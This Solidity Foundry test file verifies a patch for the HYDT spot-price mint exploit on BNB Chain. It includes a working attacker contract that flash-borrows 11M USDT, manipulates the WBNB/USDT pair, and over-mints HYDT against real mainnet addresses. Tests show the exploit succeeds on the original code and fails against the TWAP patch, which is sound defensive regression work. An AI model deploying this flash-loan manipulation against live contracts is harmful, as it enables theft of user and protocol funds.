// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "../interface.sol";

// Patch verification for the HYDT (BSC, Oct 2024) spot-price mint.
//
// The fix (patch/fix.diff): InitialMintV2.initialMint() values the deposited BNB at a
// time-weighted BNB/USD price built from the WBNB_TOKEN/USDT pair's cumulative price (windows of at
// least PRICE_PERIOD = 1 hour), instead of DataFetcher.quote() on the pair's live reserves, and
// reverts while no average exists. The patched runtime in patch/runtime/<address>.hex is the
// patched source (patch/src/...) compiled with the on-chain contract's exact compiler settings,
// immutables carried over; it is built by crypto-training's scripts/build-poc-patch.mjs and is
// the same code the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2024-10-HYDT_exp --match-path test/HYDT_patch.sol -vv

interface IInitialMintPatched {
    function initialMint() external payable;
    function updatePrice() external;
    function PRICE_PERIOD() external view returns (uint256);
}

IWBNB constant WBNB_TOKEN = IWBNB(payable(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c));
IERC20 constant USDT_TOKEN = IERC20(0x55d398326f99059fF775485246999027B3197955);
IERC20 constant HYDT_TOKEN = IERC20(0x9810512Be701801954449408966c630595D0cD51);
address constant MINT_V2 = 0xA2268Fcc2FE7A2Bb755FbE5A7B3Ac346ddFeDB9B;
address constant RESERVE = 0xc5161aE3437C08036B98bDb58cfE6bBfF876c177;
address constant WBNB_USDT_PAIR = 0x16b9a82891338f9bA80E2D6970FddA79D1eb0daE;
Uni_Pair_V3 constant FLASH_POOL = Uni_Pair_V3(0x92b7807bF19b7DDdf89b706143896d05228f3121);
Uni_Router_V2 constant ROUTER = Uni_Router_V2(0x10ED43C718714eb63d5aA57B78B54704E256024E);
Uni_Router_V3 constant ROUTER_V3 = Uni_Router_V3(0x1b81D678ffb9C0263b24A97847620C99d213eB14);

/// The DeFiHackLabs attack from test/HYDT_exp.sol, moved into its own contract so it can run
/// against both versions. Same calls, same amounts; the result of initialMint() is ignored as in
/// the original.
contract HYDTAttacker {
    uint256 borrow_amount;

    function attack() external {
        borrow_amount = 11_000_000 ether;
        FLASH_POOL.flash(address(this), borrow_amount, 0, "");
    }

    function pancakeV3FlashCallback(uint256 fee0, uint256, bytes memory) external {
        swap_token_to_token(address(USDT_TOKEN), address(WBNB_TOKEN), USDT_TOKEN.balanceOf(address(this)));
        WBNB_TOKEN.withdraw(11 ether);
        (bool success,) = MINT_V2.call{value: 11 ether}(abi.encodeWithSignature("initialMint()"));
        success;
        uint256 v3_amount = HYDT_TOKEN.balanceOf(address(this)) / 2;
        HYDT_TOKEN.approve(address(ROUTER_V3), v3_amount);
        Uni_Router_V3.ExactInputSingleParams memory _Params = Uni_Router_V3.ExactInputSingleParams({
            tokenIn: address(HYDT_TOKEN),
            tokenOut: address(USDT_TOKEN),
            deadline: type(uint256).max,
            recipient: address(this),
            amountIn: v3_amount,
            amountOutMinimum: 0,
            sqrtPriceLimitX96: 0,
            fee: 500
        });
        ROUTER_V3.exactInputSingle(_Params);
        swap_token_to_token(address(HYDT_TOKEN), address(WBNB_TOKEN), HYDT_TOKEN.balanceOf(address(this)) / 2);
        swap_token_to_token(address(HYDT_TOKEN), address(USDT_TOKEN), HYDT_TOKEN.balanceOf(address(this)));
        swap_token_to_token(address(WBNB_TOKEN), address(USDT_TOKEN), WBNB_TOKEN.balanceOf(address(this)));
        USDT_TOKEN.transfer(address(FLASH_POOL), borrow_amount + fee0);
    }

    function swap_token_to_token(address a, address b, uint256 amount) internal {
        IERC20(a).approve(address(ROUTER), amount);
        address[] memory path = new address[](2);
        path[0] = address(a);
        path[1] = address(b);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(amount, 0, path, address(this), block.timestamp);
    }

    receive() external payable {}
}

contract HYDTPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xa2268fcc2fe7a2bb755fbe5a7b3ac346ddfedb9b.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 42_985_310);
        vm.label(MINT_V2, "InitialMintV2");
        vm.label(address(HYDT_TOKEN), "HYDT");
        vm.label(WBNB_USDT_PAIR, "WBNB/USDT pair");
    }

    function _applyPatch() internal {
        vm.etch(MINT_V2, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Honest BNB price from the pair's reserves (token0 = USDT_TOKEN, token1 = WBNB_TOKEN), 18 decimals.
    function _spotUsdPerBnb() internal view returns (uint256) {
        (uint256 r0, uint256 r1,) = Uni_Pair_V2(WBNB_USDT_PAIR).getReserves();
        return (r0 * 1e18) / r1;
    }

    /// Lets the patched contract take its first observation, then one window later.
    function _warmPrice() internal {
        IInitialMintPatched(MINT_V2).updatePrice();
        vm.warp(block.timestamp + IInitialMintPatched(MINT_V2).PRICE_PERIOD());
        vm.roll(block.number + 1200);
    }

    /// Control: on the original code the attack over-mints HYDT and ends with ~5,702 USDT_TOKEN.
    function test_vulnerable_overMintsHYDT() public {
        uint256 supplyBefore = HYDT_TOKEN.totalSupply();
        HYDTAttacker attacker = new HYDTAttacker();
        attacker.attack();
        uint256 minted = HYDT_TOKEN.totalSupply() - supplyBefore;
        emit log_named_decimal_uint("vulnerable: HYDT minted for 11 BNB", minted, 18);
        emit log_named_decimal_uint("vulnerable: attacker USDT profit", USDT_TOKEN.balanceOf(address(attacker)), 18);
        assertGt(minted, 50_000 ether, "11 BNB minted >50k HYDT");
        assertGt(USDT_TOKEN.balanceOf(address(attacker)), 5_000 ether, "attack profitable");
    }

    /// Same attack, same fork state, patched code: initialMint() reverts (no time-weighted
    /// price exists), nothing is minted, the whole flash-loan transaction unwinds.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 supplyBefore = HYDT_TOKEN.totalSupply();
        uint256 reserveBefore = RESERVE.balance;
        HYDTAttacker attacker = new HYDTAttacker();
        vm.expectRevert(bytes("AS"));
        attacker.attack();
        emit log_named_decimal_uint("patched: HYDT minted", HYDT_TOKEN.totalSupply() - supplyBefore, 18);
        emit log_named_decimal_uint("patched: attacker USDT", USDT_TOKEN.balanceOf(address(attacker)), 18);
        assertEq(HYDT_TOKEN.totalSupply(), supplyBefore, "no HYDT minted");
        assertEq(RESERVE.balance, reserveBefore, "reserve unchanged");
        assertEq(USDT_TOKEN.balanceOf(address(attacker)), 0, "no profit");
    }

    /// With a ready one-hour average, the same attack still runs its dump first, but the mint
    /// prices 11 BNB at the averaged (honest) price, so the flash loan cannot be repaid.
    function test_patched_exploitBlockedWithReadyPrice() public {
        _applyPatch();
        _warmPrice();
        uint256 supplyBefore = HYDT_TOKEN.totalSupply();
        HYDTAttacker attacker = new HYDTAttacker();
        vm.expectRevert(bytes("BEP20: transfer amount exceeds balance"));
        attacker.attack();
        assertEq(HYDT_TOKEN.totalSupply(), supplyBefore, "nothing minted");
        assertEq(USDT_TOKEN.balanceOf(address(attacker)), 0, "no profit");
    }

    /// The dump alone: after crashing the WBNB_TOKEN reserve with 11M USDT_TOKEN, the patched mint still
    /// pays 11 BNB at the averaged price (~6,280 HYDT_TOKEN), not at the manipulated one (~54,258).
    function test_patched_dumpDoesNotMoveMintPrice() public {
        _applyPatch();
        _warmPrice();
        uint256 honest = _spotUsdPerBnb();

        deal(address(USDT_TOKEN), address(this), 11_000_000 ether);
        USDT_TOKEN.approve(address(ROUTER), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(USDT_TOKEN);
        path[1] = address(WBNB_TOKEN);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            11_000_000 ether, 0, path, address(this), block.timestamp
        );
        uint256 manipulated = _spotUsdPerBnb();
        emit log_named_decimal_uint("pair spot USD/BNB before dump", honest, 18);
        emit log_named_decimal_uint("pair spot USD/BNB after dump", manipulated, 18);
        assertGt(manipulated, honest * 8, "dump moved the spot price ~8.6x");

        vm.deal(address(this), 11 ether);
        uint256 before = HYDT_TOKEN.balanceOf(address(this));
        IInitialMintPatched(MINT_V2).initialMint{value: 11 ether}();
        uint256 minted = HYDT_TOKEN.balanceOf(address(this)) - before;
        emit log_named_decimal_uint("patched: HYDT minted for 11 BNB", minted, 18);
        assertApproxEqRel(minted, 11 * honest, 0.001e18, "minted at the averaged price");
    }

    /// Honest flow: once the average is ready, initialMint() mints 1 HYDT per USD of BNB at the
    /// pair's averaged price and forwards the BNB to the Reserve.
    function test_patched_honestMintAtAveragePrice() public {
        _applyPatch();
        address alice = makeAddr("alice");
        vm.deal(alice, 2 ether);

        vm.prank(alice);
        vm.expectRevert(bytes("InitialMint: BNB price not ready"));
        IInitialMintPatched(MINT_V2).initialMint{value: 1 ether}();

        _warmPrice();
        uint256 reserveBefore = RESERVE.balance;
        vm.prank(alice);
        IInitialMintPatched(MINT_V2).initialMint{value: 1 ether}();
        emit log_named_decimal_uint("alice HYDT for 1 BNB", HYDT_TOKEN.balanceOf(alice), 18);
        assertApproxEqRel(HYDT_TOKEN.balanceOf(alice), _spotUsdPerBnb(), 0.001e18, "1 HYDT per USD");
        assertEq(RESERVE.balance, reserveBefore + 1 ether, "BNB forwarded to Reserve");
    }

    receive() external payable {}
}
